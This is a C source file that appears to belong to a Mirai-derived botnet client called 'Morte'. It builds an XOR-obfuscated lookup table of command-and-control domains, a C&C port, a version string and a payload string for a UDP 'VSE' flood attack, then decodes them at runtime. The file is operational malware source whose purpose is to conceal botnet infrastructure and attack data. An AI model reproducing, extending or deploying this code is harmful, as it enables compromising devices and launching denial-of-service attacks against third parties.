#define _GNU_SOURCE

#ifdef DEBUG
#include <stdio.h>
#endif
#include <stdint.h>
#include <stdlib.h>

#include "headers/table.h"
#include "headers/util.h"

uint32_t table_key = 0x5FF176B1;
struct table_value table[TABLE_MAX_KEYS];

void table_init(void)
{
    add_entry(TABLE_CNC_DOMAIN0, "\x08\x1A\x0D\x0F\x08\x1F\x08\x0C\x47\x0D\x1C\x0A\x02\x0D\x07\x1A\x47\x06\x1B\x0E\x69", 21);
    add_entry(TABLE_CNC_DOMAIN1, "\x0A\x1F\x08\x1E\x1B\x1A\x47\x0D\x1C\x0A\x02\x0D\x07\x1A\x47\x06\x1B\x0E\x69", 19);
    add_entry(TABLE_CNC_DOMAIN2, "\x0F\x08\x1A\x0D\x1F\x47\x0D\x1C\x0A\x02\x0D\x07\x1A\x47\x06\x1B\x0E\x69", 18);
    add_entry(TABLE_CNC_DOMAIN3, "\x1A\x08\x1F\x08\x1A\x1E\x1A\x0D\x47\x0D\x1C\x0A\x02\x0D\x07\x1A\x47\x06\x1B\x0E\x69", 21);
    add_entry(TABLE_CNC_DOMAIN4, "\x1F\x04\x02\x05\x1A\x0F\x0D\x1F\x47\x0D\x1C\x0A\x02\x0D\x07\x1A\x47\x06\x1B\x0E\x69", 21);
    add_entry(TABLE_CNC_PORT, "\x46\x30", 2);
    add_entry(TABLE_VERSION, "\x5D\x47\x59\x69", 4);
    add_entry(TABLE_ATK_VSE, "\x3A\x06\x1C\x1B\x0A\x0C\x49\x2C\x07\x0E\x00\x07\x0C\x49\x38\x1C\x0C\x1B\x10\x69", 20);
}

void table_unlock_val(uint8_t id)
{
    struct table_value *val = &table[id];

#ifdef DEBUG
    if (!val->locked)
    {
        printf("[Morte_table] Tried to double-unlock value %d\n", id);
        return;
    }
#endif

    toggle_obf(id);
}

void table_lock_val(uint8_t id)
{
    struct table_value *val = &table[id];

#ifdef DEBUG
    if (val->locked)
    {
        printf("[Morte_table] Tried to double-lock value\n");
        return;
    }
#endif

    toggle_obf(id);
}

char *table_retrieve_val(int id, int *len)
{
    struct table_value *val = &table[id];

#ifdef DEBUG
    if (val->locked)
    {
        printf("[Morte_table] Tried to access table.%d but it is locked\n", id);
        return NULL;
    }
#endif

    if (len != NULL)
        *len = (int)val->val_len;
    return val->val;
}

static void add_entry(uint8_t id, char *buf, int buf_len)
{
    char *cpy = malloc(buf_len);

    util_memcpy(cpy, buf, buf_len);

    table[id].val = cpy;
    table[id].val_len = (uint16_t)buf_len;
#ifdef DEBUG
    table[id].locked = TRUE;
#endif
}

static void toggle_obf(uint8_t id)
{
    int i;
    struct table_value *val = &table[id];
    uint8_t k1 = table_key & 0xff,
            k2 = (table_key >> 8) & 0xff,
            k3 = (table_key >> 16) & 0xff,
            k4 = (table_key >> 24) & 0xff;

    for (i = 0; i < val->val_len; i++)
    {
        val->val[i] ^= k1;
        val->val[i] ^= k2;
        val->val[i] ^= k3;
        val->val[i] ^= k4;
    }

#ifdef DEBUG
    val->locked = !val->locked;
#endif
}
